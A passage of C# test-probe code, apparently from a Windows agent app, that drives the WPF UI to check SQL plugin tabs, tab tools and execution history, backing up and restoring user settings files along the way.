                    + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                    + Environment.NewLine + sb;
                File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                AppLogger.Info("[pluginlistprobe] " + report.Replace(Environment.NewLine, " | "));
                exit = fail.Count == 0 ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            AppLogger.Info("[pluginlistprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--pluginlistprobe 辅助：收集可视树全部 TextBlock 文本（| 连接）。</summary>
        private static List<string> CollectTexts(object visual)
        {
            var texts = new List<string>();
            var tb = visual as System.Windows.Controls.TextBlock;
            if (tb != null) texts.Add(tb.Text ?? "");
            if (visual is System.Windows.Media.Visual v)
            {
                int n = System.Windows.Media.VisualTreeHelper.GetChildrenCount(v);
                for (int i = 0; i < n; i++)
                    texts.AddRange(CollectTexts(System.Windows.Media.VisualTreeHelper.GetChild(v, i)));
            }
            return texts;
        }

        /// <summary>--pluginlistprobe 辅助：在「插件」页签可视树里找含指定行文本的卡片行内的 FluentSwitch。
        /// 行结构＝Border 卡（含 TextBlock 名称列 + SwitchHost→FluentSwitch）；重建后每次重找（旧开关已弃用）。</summary>
        private static WinAgent.UI.Wpf.FluentSwitch FindSwitchByRowText(MainWindow main, string rowText)
        {
            var content = main.GuiTestSideTabContentByTitle("插件");
            return FindSwitchIn(content, rowText);
        }

        private static WinAgent.UI.Wpf.FluentSwitch FindSwitchIn(object node, string rowText)
        {
            var tb = node as System.Windows.Controls.TextBlock;
            if (tb != null && string.Equals(tb.Text, rowText, StringComparison.Ordinal))
            {
                // 上溯到行卡 Border（含开关），再下钻找 FluentSwitch
                var cur = tb as System.Windows.DependencyObject;
                while (cur != null && !(cur is System.Windows.Controls.Border)) cur = System.Windows.Media.VisualTreeHelper.GetParent(cur);
                return cur == null ? null : FindSwitchDown(cur);
            }
            if (node is System.Windows.Media.Visual v)
            {
                int n = System.Windows.Media.VisualTreeHelper.GetChildrenCount(v);
                for (int i = 0; i < n; i++)
                {
                    var hit = FindSwitchIn(System.Windows.Media.VisualTreeHelper.GetChild(v, i), rowText);
                    if (hit != null) return hit;
                }
            }
            return null;
        }

        private static WinAgent.UI.Wpf.FluentSwitch FindSwitchDown(System.Windows.DependencyObject node)
        {
            if (node is WinAgent.UI.Wpf.FluentSwitch sw) return sw;
            if (node == null) return null;
            int n = System.Windows.Media.VisualTreeHelper.GetChildrenCount(node);
            for (int i = 0; i < n; i++)
            {
                var hit = FindSwitchDown(System.Windows.Media.VisualTreeHelper.GetChild(node, i));
                if (hit != null) return hit;
            }
            return null;
        }

        /// <summary>--sqlmultiprobe：真实 SQL 插件多实例端到端探针（2026-11-06 用户「货不对板」复核）。
        /// 与 --sidetabprobe（假探针项）相对：走宿主→插件真实链路——等 plugin:sql 登记，从 ＋ 菜单
        /// 两次打开 SQL，断言标题 SQL/SQL 2、两张内容实例互异、页头宽 ≥96；PNG=整窗/标题行/＋菜单弹层。
        /// 2026-11-08 增补页签命令三工具（sql_tab_new/close/save）：反射插件第二实例取真描述符，
        /// worker 线程调 Invoke（RunsOffSta 真实路径 + AddTabScoping），断言后台建签不抢焦点、
        /// UTF-8 BOM 落盘/写回源文件、未保存拒绝/force 丢弃/已保存直关、权限卡预览与错签文案。</summary>
        private static void RunSqlMultiProbe(string outFile, string pngDir)
        {
            InitCommon();
            if (Config.Agent.Plugins == null) Config.Agent.Plugins = new System.Collections.Generic.Dictionary<string, Core.Plugins.PluginStateRecord>();
            Config.Agent.Plugins["sql"] = new Core.Plugins.PluginStateRecord { State = Core.Plugins.PluginStates.Enabled };
            // 用户真实 tabs.json 备份归一（首实例打开会恢复档案，探针断言需要干净开局）
            string probeTabsPath = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent", "sqlpane", "tabs.json");
            string probeTabsBackup = null;
            try
            {
                if (File.Exists(probeTabsPath)) probeTabsBackup = File.ReadAllText(probeTabsPath);
                Directory.CreateDirectory(Path.GetDirectoryName(probeTabsPath));
                File.WriteAllText(probeTabsPath, "{\"Version\":1,\"Tabs\":[],\"Active\":0}");
            }
            catch { }
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            MainWindow main = null;
            try { main = new MainWindow(Config); }
            catch (Exception ex)
            {
                try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                try { if (probeTabsBackup != null) File.WriteAllText(probeTabsPath, probeTabsBackup); } catch { }
                Environment.Exit(2);
                return;
            }
            int exit = 2;
            main.Loaded += async (s, e) =>
            {
                var sb = new System.Text.StringBuilder();
                var fail = new List<string>();
                Action<bool, string, string> check = (cond, name, detail) =>
                {
                    sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                    if (!cond) fail.Add(name);
                };
                // SQL 工作台探针面（插件 internal GuiTest 访问器；宿主不引用插件类型——反射取）
                Func<object, string, System.Reflection.PropertyInfo> paneProp = (pane, name) =>
                {
                    try { return pane?.GetType().GetProperty(name, System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic); }
                    catch { return null; }
                };
                Func<object, string, System.Reflection.MethodInfo> paneMethod = (pane, name) =>
                {
                    try { return pane?.GetType().GetMethod(name, System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic); }
                    catch { return null; }
                };
                Func<object, string> paneTitles = pane =>
                {
                    try
                    {
                        var list = paneProp(pane, "GuiTestTabTitles")?.GetValue(pane) as System.Collections.IEnumerable;
                        var parts = new List<string>();
                        if (list != null) foreach (var x in list) parts.Add(x as string ?? "");
                        return string.Join("|", parts);
                    }
                    catch { return ""; }
                };
                Func<object, string> paneText = pane =>
                {
                    try
                    {
                        var ed = paneProp(pane, "GuiTestEditor")?.GetValue(pane) as System.Windows.Controls.TextBox;
                        return ed != null ? ed.Text : "";
                    }
                    catch { return ""; }
                };
                Action<object, string> paneSetText = (pane, text) =>
                {
                    try
                    {
                        var ed = paneProp(pane, "GuiTestEditor")?.GetValue(pane) as System.Windows.Controls.TextBox;
                        if (ed != null) ed.Text = text;
                    }
                    catch { }
                };
                try
                {
                    // 插件后台激活异步——轮询登记（--plugpaneprobe 同口径，最长 20s）
                    bool registered = false;
                    for (int i = 0; i < 40; i++)
                    {
                        await main.Dispatcher.InvokeAsync(() => { registered = WinAgent.UI.SidePaneRegistry.Find("plugin:sql") != null; });
                        if (registered) break;
                        await Task.Delay(500);
                    }
                    check(registered, "SQL 插件已登记进侧栏注册表", "registered=" + registered);

                    await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                    await Task.Delay(600);

                    string launcher = "", menu = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        launcher = main.GuiTestSideLauncherTitles() ?? "";
                        menu = main.GuiTestSideTabMenuTitles() ?? "";
                    });
                    check(launcher.IndexOf("SQL", StringComparison.Ordinal) >= 0, "空态启动器含 SQL", "titles=[" + launcher + "]");
                    check(menu.IndexOf("SQL", StringComparison.Ordinal) >= 0, "＋菜单含 SQL", "menu=[" + menu + "]");
                    check(launcher.IndexOf("独立终端窗口", StringComparison.Ordinal) < 0
                        && menu.IndexOf("独立终端窗口", StringComparison.Ordinal) < 0,
                        "两处均无「独立终端窗口」", "");

                    // 点 ＋：菜单几何 + 弹层渲染（ContextMenu 独立弹窗，标题行 PNG 不含它）
                    bool menuOpened = false;
                    await main.Dispatcher.InvokeAsync(() => menuOpened = main.GuiTestClickAddTabButton());
                    await Task.Delay(400);
                    string menuGeom = "";
                    await main.Dispatcher.InvokeAsync(() => menuGeom = main.GuiTestSideTabMenuGeometry() ?? "");
                    check(menuOpened && menuGeom.Length > 0, "点＋弹出选择菜单", "geom=[" + menuGeom + "]");
                    if (pngDir != null)
                    {
                        try
                        {
                            Directory.CreateDirectory(pngDir);
                            main.GuiTestSaveSideTabMenuPng(Path.Combine(pngDir, "sqlmulti-menu.png"));
                        }
                        catch { }
                    }

                    // 第一次从菜单开 SQL
                    bool click1 = false;
                    await main.Dispatcher.InvokeAsync(() => click1 = main.GuiTestClickSideTabMenuItem("SQL"));
                    await Task.Delay(900);   // SQL 面板首次构造（树/编辑器/主题）
                    int count1 = -1; string titles1 = "", widths1 = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        count1 = main.GuiTestSideTabCount;
                        titles1 = main.GuiTestSideTabTitles() ?? "";
                        widths1 = main.GuiTestSideTabHeaderWidths() ?? "";
                    });
                    check(click1 && count1 == 1 && titles1 == "SQL", "菜单开首张 SQL 页签",
                        "count=" + count1 + " titles=[" + titles1 + "] widths=[" + widths1 + "]");
                    // 第一工作台写一句草稿：第二工作台若仍复用根会话/草稿会立刻暴露
                    object c1Early = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        c1Early = main.GuiTestSideTabContentByTitle("SQL");
                        paneSetText(c1Early, "SELECT 'probe-a'");
                    });
                    if (pngDir != null)
                    {
                        try { main.GuiTestSaveTitleRowPng(Path.Combine(pngDir, "sqlmulti-row1.png")); } catch { }
                    }

                    // 第二次从菜单开 SQL = 同类型插件多开
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                    await Task.Delay(250);
                    bool click2 = false;
                    await main.Dispatcher.InvokeAsync(() => click2 = main.GuiTestClickSideTabMenuItem("SQL"));
                    await Task.Delay(900);
                    int count2 = -1; string titles2 = "", widths2 = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        count2 = main.GuiTestSideTabCount;
                        titles2 = main.GuiTestSideTabTitles() ?? "";
                        widths2 = main.GuiTestSideTabHeaderWidths() ?? "";
                    });
                    check(click2 && count2 == 2, "同类型插件开出第二张页签",
                        "count=" + count2 + " titles=[" + titles2 + "]");
                    check(titles2 == "SQL|SQL 2", "第二张页签带序号", "titles=[" + titles2 + "]");
                    int w1 = 0;
                    var wp = widths2.Split('|');
                    if (wp.Length > 0) int.TryParse(wp[0], out w1);
                    check(w1 >= 96, "页签头宽 ≥96", "widths=[" + widths2 + "]");
                    object c1 = null, c2 = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        c1 = main.GuiTestSideTabContentByTitle("SQL");
                        c2 = main.GuiTestSideTabContentByTitle("SQL 2");
                    });
                    check(c1 != null && c2 != null && !ReferenceEquals(c1, c2), "两张 SQL 内容实例互不相同",
                        "t1=" + (c1?.GetType().Name ?? "null") + " t2=" + (c2?.GetType().Name ?? "null")
                        + " same=" + ReferenceEquals(c1, c2));
                    // 多实例独立工作台（2026-11-06）：根会话/首签会话/页签序号/草稿全隔离
                    string paneTitles1 = "", paneTitles2 = "", paneText1 = "", paneText2 = "";
                    object paneState1 = null, paneState2 = null, paneSession1 = null, paneSession2 = null;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        paneTitles1 = paneTitles(c1);
                        paneTitles2 = paneTitles(c2);
                        paneText1 = paneText(c1);
                        paneText2 = paneText(c2);
                        paneState1 = paneProp(c1, "GuiTestState")?.GetValue(c1);
                        paneState2 = paneProp(c2, "GuiTestState")?.GetValue(c2);
                        var m = paneMethod(c1, "GuiTestTabSessionAt");
                        paneSession1 = m?.Invoke(c1, new object[] { 0 });
                        paneSession2 = m?.Invoke(c2, new object[] { 0 });
                    });
                    check(paneState1 != null && paneState2 != null && !ReferenceEquals(paneState1, paneState2),
                        "两工作台根会话互不相同", "same=" + ReferenceEquals(paneState1, paneState2));
                    check(paneSession1 != null && paneSession2 != null && !ReferenceEquals(paneSession1, paneSession2),
                        "两工作台首签会话互不相同", "same=" + ReferenceEquals(paneSession1, paneSession2));
                    check(paneTitles2 == "查询 1", "第二工作台页签序号从 查询 1 起", "titles=[" + paneTitles2 + "]");
                    check(paneTitles1 == "查询 1", "第一工作台页签标题不受影响", "titles=[" + paneTitles1 + "]");
                    check(paneText2 == "", "第二工作台不复制第一工作台草稿", "text=[" + paneText2 + "]");
                    check(paneText1 == "SELECT 'probe-a'", "第一工作台草稿原样保留", "text=[" + paneText1 + "]");
                    if (pngDir != null)
                    {
                        try
                        {
                            main.GuiTestSaveTitleRowPng(Path.Combine(pngDir, "sqlmulti-row2.png"));
                            main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlmulti-window.png"));
                        }
                        catch { }
                    }

                    // ── 页签命令三工具（2026-11-08）：真面板 + 真描述符 Invoke（含 AddTabScoping）──
                    // 工具 RunsOffSta：调用方在 worker 线程，RunTabUi 经 Dispatcher.Invoke 回 UI——
                    // 探针用 await 等（不阻塞 UI 线程，否则 Invoke 永远排不上）。
                    object tabPlugin = null;
                    var tabTools = new Dictionary<string, object>();
                    string tabPluginErr = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        try
                        {
                            var pt = c2.GetType().Assembly.GetType("WinAgent.Sql.Plugin.SqlPlugin");
                            tabPlugin = Activator.CreateInstance(pt);
                            pt.GetMethod("Initialize").Invoke(tabPlugin, new object[] { null });
                            var tools = (System.Collections.IEnumerable)pt.GetMethod("GetTools").Invoke(tabPlugin, null);
                            foreach (var t in tools)
                            {
                                var nm = t.GetType().GetProperty("Name").GetValue(t) as string;
                                if (nm == "sql_tab_new" || nm == "sql_tab_close" || nm == "sql_tab_save") tabTools[nm] = t;
                            }
                        }
                        catch (Exception ex) { tabPluginErr = ex.GetBaseException().Message; }
                    });
                    check(tabTools.Count == 3, "A12 页签三工具描述符可反射", "n=" + tabTools.Count + " err=" + tabPluginErr);
                    Func<string, string, string> tabPreview = (name, json) =>
                    {
                        object d;
                        if (!tabTools.TryGetValue(name, out d)) return "ERROR: missing " + name;
                        try
                        {
                            var f = (Delegate)d.GetType().GetProperty("PermissionPreviewBuilder").GetValue(d, null);
                            return f != null ? (string)f.DynamicInvoke(new object[] { json }) : "";
                        }
                        catch (Exception ex) { return "ERROR: " + ex.GetBaseException().Message; }
                    };
                    Func<string, string, Task<string>> tabInvoke = async (name, json) =>
                    {
                        object d;
                        if (!tabTools.TryGetValue(name, out d)) return "ERROR: missing " + name;
                        var inv = (Delegate)d.GetType().GetProperty("Invoke").GetValue(d, null);
                        var task = Task.Run(() =>
                        {
                            try { return (string)inv.DynamicInvoke(new object[] { json, System.Threading.CancellationToken.None, null }); }
                            catch (Exception ex) { return "EXCEPTION: " + ex.GetBaseException().Message; }
                        });
                        var done = await Task.WhenAny(task, Task.Delay(20000));
                        return done == task ? await task : "ERROR: probe timeout (20s)";
                    };
                    Func<string, string> flat = t => (t ?? "").Replace("\r\n", "\\n").Replace("\n", "\\n");
                    Func<object, int> activeIdx = pane =>
                    {
                        try { return (int)(paneProp(pane, "GuiTestActiveTabIndex")?.GetValue(pane) ?? -1); }
                        catch { return -1; }
                    };

                    // A12 新建（默认后台）：2 号页签出现，活动仍 1 号（编辑器内容不变）
                    string rNew = await tabInvoke("sql_tab_new", "{\"title\":\"probe-ai\",\"text\":\"SELECT 42\"}");
                    string tNew = ""; int aNew = -1; string textNew = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        tNew = paneTitles(c2);
                        aNew = activeIdx(c2);
                        textNew = paneText(c2);
                    });
                    check(rNew.StartsWith("OK: 已新建页签 2「probe-ai」", StringComparison.Ordinal),
                        "A12 sql_tab_new 建第 2 签", "r=[" + flat(rNew) + "]");
                    check(tNew == "查询 1|probe-ai" && aNew == 0 && textNew == "",
                        "A12 后台建签不抢焦点", "titles=[" + tNew + "] active=" + aNew + " text=[" + textNew + "]");

                    // A13 保存：UTF-8 BOM 落盘；不带 path 再存=写回源文件
                    string probeSqlPath = Path.Combine(Path.GetTempPath(), "winagent-probe-tab-" + Guid.NewGuid().ToString("N") + ".sql");
                    string rSave = await tabInvoke("sql_tab_save",
                        "{\"tab\":\"probe-ai\",\"path\":\"" + probeSqlPath.Replace("\\", "\\\\") + "\"}");
                    string savedText = ""; bool savedBom = false;
                    try
                    {
                        if (File.Exists(probeSqlPath))
                        {
                            var bytes = File.ReadAllBytes(probeSqlPath);
                            savedBom = bytes.Length >= 3 && bytes[0] == 0xEF && bytes[1] == 0xBB && bytes[2] == 0xBF;
                            savedText = File.ReadAllText(probeSqlPath, new System.Text.UTF8Encoding(false));
                        }
                    }
                    catch { }
                    check(rSave.StartsWith("OK: 已保存页签 2「probe-ai」", StringComparison.Ordinal)
                        && savedBom && savedText == "SELECT 42",
                        "A13 sql_tab_save UTF-8 BOM 落盘",
                        "r=[" + flat(rSave) + "] bom=" + savedBom + " text=[" + savedText + "]");
                    string rSave2 = await tabInvoke("sql_tab_save", "{\"tab\":\"probe-ai\"}");
                    check(rSave2.StartsWith("OK: 已保存页签 2「probe-ai」", StringComparison.Ordinal)
                        && rSave2.Contains("写回源文件"),
                        "A13 不带 path 写回源文件", "r=[" + flat(rSave2) + "]");

                    // A14 关闭保护：未保存默认拒绝；force 丢弃；已保存页签直接关
                    string rDirty = await tabInvoke("sql_tab_new", "{\"title\":\"probe-dirty\",\"text\":\"SELECT 99\",\"activate\":true}");
                    string tDirty = ""; int aDirty = -1; string textDirty = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        tDirty = paneTitles(c2);
                        aDirty = activeIdx(c2);
                        textDirty = paneText(c2);
                    });
                    check(rDirty.StartsWith("OK: 已新建页签 3「probe-dirty」", StringComparison.Ordinal)
                        && tDirty == "查询 1|probe-ai|probe-dirty" && aDirty == 2 && textDirty == "SELECT 99",
                        "A14 activate=true 激活新签",
                        "r=[" + flat(rDirty) + "] titles=[" + tDirty + "] active=" + aDirty + " text=[" + textDirty + "]");
                    if (pngDir != null)
                    {
                        try
                        {
                            main.UpdateLayout();
                            main.GuiTestSaveWindowPng(Path.Combine(pngDir, "sqlmulti-tabtools.png"));
                        }
                        catch { }
                    }
                    string rRefuse = await tabInvoke("sql_tab_close", "{\"tab\":\"probe-dirty\"}");
                    string tRefuse = "";
                    await main.Dispatcher.InvokeAsync(() => tRefuse = paneTitles(c2));
                    check(rRefuse.StartsWith("ERROR:", StringComparison.Ordinal) && rRefuse.Contains("force=true")
                        && tRefuse == "查询 1|probe-ai|probe-dirty",
                        "A14 未保存拒绝关闭", "r=[" + flat(rRefuse) + "] titles=[" + tRefuse + "]");
                    string rForce = await tabInvoke("sql_tab_close", "{\"tab\":\"probe-dirty\",\"force\":true}");
                    string rCloseSaved = await tabInvoke("sql_tab_close", "{\"tab\":\"probe-ai\"}");
                    string tClosed = ""; int aClosed = -1;
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        tClosed = paneTitles(c2);
                        aClosed = activeIdx(c2);
                    });
                    check(rForce.StartsWith("OK: 已关闭页签 3「probe-dirty」", StringComparison.Ordinal)
                        && rForce.Contains("未保存内容已丢弃"),
                        "A14 force 丢弃未保存", "r=[" + flat(rForce) + "]");
                    check(rCloseSaved.StartsWith("OK: 已关闭页签 2「probe-ai」", StringComparison.Ordinal)
                        && rCloseSaved.Contains("内容已保存于") && tClosed == "查询 1" && aClosed == 0,
                        "A14 已保存页签直关",
                        "r=[" + flat(rCloseSaved) + "] titles=[" + tClosed + "] active=" + aClosed);

                    // A15 权限卡预览 + 显式错签（不悄悄落到活动页签）
                    string pClose = tabPreview("sql_tab_close", "{\"tab\":\"1\"}");
                    string pSave = tabPreview("sql_tab_save", "{\"tab\":\"1\",\"path\":\"C:\\\\probe\\\\x.sql\"}");
                    check(pClose.Contains("关闭 页签 1「查询 1」") && pClose.Contains("force=true"),
                        "A15 关闭权限卡预览", "p=[" + flat(pClose) + "]");
                    check(pSave.Contains("保存 页签 1「查询 1」") && pSave.Contains("C:\\probe\\x.sql") && pSave.Contains("UTF-8 BOM"),
                        "A15 保存权限卡预览", "p=[" + flat(pSave) + "]");
                    string rMissing = await tabInvoke("sql_tab_new", "{\"tab\":\"999\"}");
                    check(rMissing.StartsWith("ERROR: 未找到页签", StringComparison.Ordinal),
                        "A15 显式目标不存在给错误", "r=[" + flat(rMissing) + "]");
                    try { if (File.Exists(probeSqlPath)) File.Delete(probeSqlPath); } catch { }

                    // 关第二张：第一张存活；再关第一张：空
                    bool closed2 = false;
                    await main.Dispatcher.InvokeAsync(() => closed2 = main.GuiTestCloseSideTabByTitle("SQL 2"));
                    await Task.Delay(500);
                    int countAfter = -1; string titlesAfter = "";
                    await main.Dispatcher.InvokeAsync(() =>
                    {
                        main.UpdateLayout();
                        countAfter = main.GuiTestSideTabCount;
                        titlesAfter = main.GuiTestSideTabTitles() ?? "";
                    });
                    check(closed2 && countAfter == 1 && titlesAfter == "SQL", "关第二张第一张存活",
                        "count=" + countAfter + " titles=[" + titlesAfter + "]");
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabByTitle("SQL"));
                    await Task.Delay(300);
                    int countZero = -1;
                    await main.Dispatcher.InvokeAsync(() => countZero = main.GuiTestSideTabCount);
                    check(countZero == 0, "全部关闭", "count=" + countZero);
                    await main.Dispatcher.InvokeAsync(() => main.GuiTestCloseSideTabMenu());
                    await Task.Delay(150);
                }
                catch (Exception ex)
                {
                    sb.AppendLine("[FAIL] exception " + ex);
                    fail.Add("exception");
                }
                string report = (fail.Count == 0 ? "RESULT=PASS" : "RESULT=FAIL")
                    + (fail.Count > 0 ? " failed=[" + string.Join(",", fail) + "]" : "")
                    + Environment.NewLine + sb;
                File.WriteAllText(outFile, report, new System.Text.UTF8Encoding(true));
                AppLogger.Info("[sqlmultiprobe] " + report.Replace(Environment.NewLine, " | "));
                exit = fail.Count == 0 ? 0 : 1;
                await Task.Delay(200);
                app.Dispatcher.InvokeShutdown();
            };
            main.WindowStartupLocation = System.Windows.WindowStartupLocation.Manual;
            main.Left = -20000;
            main.Top = 0;
            main.ShowInTaskbar = false;
            app.Run(main);
            try { ConversationStore.Shutdown(); } catch { }
            try { if (probeTabsBackup != null) File.WriteAllText(probeTabsPath, probeTabsBackup); else File.Delete(probeTabsPath); } catch { }
            AppLogger.Info("[sqlmultiprobe] exit " + exit);
            Environment.Exit(exit);
        }

        /// <summary>--sqlhistoryprobe：SQL 左栏「执行历史」端到端探针（2026-11-06 用户需求：数据面板
        /// 下部执行语句历史）。三件套（tabs/history/settings）备份归一——sqlpane 各 store 路径写死
        /// %AppData%（WINAGENT_DATA_DIR 沙箱无效），且 SQL 面板 Shutdown 会写真实 settings.json、
        /// 用户 treeCollapsed=true 会令历史断言全红；还原走 try/finally 全路径（ctor 崩溃/Loaded 异常
        /// 都不丢）。断言面走插件 internal GuiTest（反射；SqlHistoryService.RecordBatch 公共静态注入）。</summary>
        private static void RunSqlHistoryProbe(string outFile, string pngDir)
        {
            InitCommon();
            if (Config.Agent.Plugins == null) Config.Agent.Plugins = new System.Collections.Generic.Dictionary<string, Core.Plugins.PluginStateRecord>();
            Config.Agent.Plugins["sql"] = new Core.Plugins.PluginStateRecord { State = Core.Plugins.PluginStates.Enabled };
            // 三件套备份归一（探针干净开局：空历史/空页签/设置全默认且树展开）
            string dir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "WinAgent", "sqlpane");
            string tabsPath = Path.Combine(dir, "tabs.json");
            string histPath = Path.Combine(dir, "history.json");
            string setPath = Path.Combine(dir, "settings.json");
            string tabsBackup = null, histBackup = null, setBackup = null;
            Action<string, string> restoreFile = (path, backup) =>
            {
                try
                {
                    if (backup != null) File.WriteAllText(path, backup);
                    else if (File.Exists(path)) File.Delete(path);
                }
                catch { }
            };
            try
            {
                Directory.CreateDirectory(dir);
                if (File.Exists(tabsPath)) tabsBackup = File.ReadAllText(tabsPath);
                File.WriteAllText(tabsPath, "{\"Version\":1,\"Tabs\":[],\"Active\":0}");
                if (File.Exists(histPath)) histBackup = File.ReadAllText(histPath);
                File.WriteAllText(histPath, "{\"Version\":1,\"NextId\":1,\"Entries\":[]}");
                if (File.Exists(setPath)) setBackup = File.ReadAllText(setPath);
                File.WriteAllText(setPath,
                    "{\"aiSuggestions\":false,\"completionEnabled\":true,\"ghostDisableThinking\":true," +
                    "\"treeCollapsed\":false,\"treeWidth\":230,\"historyCollapsed\":false,\"historyHeight\":180}");
            }
            catch { }
            var app = new System.Windows.Application { ShutdownMode = System.Windows.ShutdownMode.OnExplicitShutdown };
            app.DispatcherUnhandledException += (s, e) =>
            {
                try { File.WriteAllText(outFile, "ui exception: " + e.Exception); } catch { }
            };
            int exit = 2;
            try
            {
                MainWindow main;
                try { main = new MainWindow(Config); }
                catch (Exception ex)
                {
                    try { File.WriteAllText(outFile, "ctor exception: " + ex); } catch { }
                    exit = 2;
                    return;
                }
                main.Loaded += async (s, e) =>
                {
                    var sb = new System.Text.StringBuilder();
                    var fail = new List<string>();
                    Action<bool, string, string> check = (cond, name, detail) =>
                    {
                        sb.AppendLine((cond ? "[PASS] " : "[FAIL] ") + name + " " + detail);
                        if (!cond) fail.Add(name);
                    };
                    Func<object, string, System.Reflection.PropertyInfo> paneProp = (o, name) =>
                    {
                        try { return o?.GetType().GetProperty(name, System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic); }
                        catch { return null; }
                    };
                    Func<object, string, System.Reflection.MethodInfo> paneMethod = (o, name) =>
                    {
                        try { return o?.GetType().GetMethod(name, System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic); }
                        catch { return null; }
                    };
                    Func<string, string> readText = p => { try { return File.Exists(p) ? File.ReadAllText(p) : ""; } catch { return ""; } };
                    try
                    {
                        // 插件登记轮询（20s 上限）
                        bool registered = false;
                        for (int i = 0; i < 40; i++)
                        {
                            await main.Dispatcher.InvokeAsync(() => { registered = WinAgent.UI.SidePaneRegistry.Find("plugin:sql") != null; });
                            if (registered) break;
                            await Task.Delay(500);
                        }
                        check(registered, "SQL 插件已登记", "registered=" + registered);
                        await main.Dispatcher.InvokeAsync(() => { main.GuiTestApplyLayoutMode(false, true, true); main.UpdateLayout(); });
                        await Task.Delay(600);

                        // 开首张 SQL
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickAddTabButton());
                        await Task.Delay(300);
                        await main.Dispatcher.InvokeAsync(() => main.GuiTestClickSideTabMenuItem("SQL"));
                        await Task.Delay(1000);
                        object pane = null;
                        await main.Dispatcher.InvokeAsync(() => { main.UpdateLayout(); pane = main.GuiTestSideTabContentByTitle("SQL"); });
                        check(pane != null, "SQL 页签已开", "pane=" + (pane?.GetType().Name ?? "null"));
                        if (pane == null) throw new Exception("no pane");

                        // 服务/类型反射面（SqlHistoryService 公共静态注入；批量帽走临时 store 注入再换回）
                        var asm = pane.GetType().Assembly;
                        var svcType = asm.GetType("WinAgent.Sql.Plugin.SqlHistoryService");
                        var entryType = asm.GetType("WinAgent.Sql.Plugin.SqlHistoryEntry");
                        var batchType = asm.GetType("WinAgent.Sql.Plugin.SqlBatchResult");
                        var storeType = asm.GetType("WinAgent.Sql.Plugin.SqlHistoryStore");
                        var srcType = asm.GetType("WinAgent.Sql.Plugin.SqlHistorySource");
                        check(svcType != null && entryType != null && batchType != null && storeType != null,
                            "历史服务类型可反射", "svc=" + (svcType != null) + " entry=" + (entryType != null));
                        Func<string, object, string, string, object, object> record = (sql, ok, server, db, source) =>
                        {
                            var res = System.Activator.CreateInstance(batchType);
                            batchType.GetField("Ok").SetValue(res, ok);
                            batchType.GetField("ElapsedMs").SetValue(res, 1500L);
                            if (!true.Equals(ok)) batchType.GetField("Error").SetValue(res, "SQL 错误 208 (行 1): 对象名无效 't'");
                            return svcType.GetMethod("RecordBatch").Invoke(null, new[] { sql, res, server, db, source });
                        };
                        object srcUser = System.Enum.Parse(srcType, "User");
                        object srcAi = System.Enum.Parse(srcType, "Ai");
                        Func<int> svcCount = () =>
                        {
                            try
                            {
                                var list = svcType.GetMethod("Snapshot").Invoke(null, null);
                                return (int)list.GetType().GetProperty("Count").GetValue(list, null);
                            }
                            catch { return -1; }
                        };
                        Action pump = () => { try { paneMethod(pane, "GuiTestPumpHistoryRefresh")?.Invoke(pane, null); } catch { } };

                        // ① 分区结构与空态
                        object tree = null, hp = null;
                        double rowH = -1, setTop = -1, hpTop = -1, treeAH = -1, setBottom = -1;
                        int emptyVisibleMark = 0, histCount = -1;
                        await main.Dispatcher.InvokeAsync(() =>
                        {
                            tree = paneProp(pane, "GuiTestTree")?.GetValue(pane);
                            hp = paneProp(pane, "GuiTestHistoryPanel")?.GetValue(pane);
                            rowH = (double)paneProp(pane, "GuiTestHistoryRowHeight").GetValue(pane);
                            histCount = (int)paneProp(pane, "GuiTestHistoryCount").GetValue(pane);
                            emptyVisibleMark = hp != null && (bool)hp.GetType().GetProperty("GuiTestEmptyVisible",
                                System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic).GetValue(hp, null) ? 1 : 0;
                            var settingsBtn = tree.GetType().GetProperty("SettingsButton",
                                System.Reflection.BindingFlags.Instance | System.Reflection.BindingFlags.NonPublic).GetValue(tree);
                            var treeUi = (System.Windows.UIElement)tree;
                            var btnUi = (System.Windows.UIElement)settingsBtn;
                            treeAH = ((System.Windows.FrameworkElement)tree).ActualHeight;
                            hpTop = ((System.Windows.UIElement)hp).TranslatePoint(new System.Windows.Point(0, 0), treeUi).Y;
                            setTop = btnUi.TranslatePoint(new System.Windows.Point(0, 0), treeUi).Y;
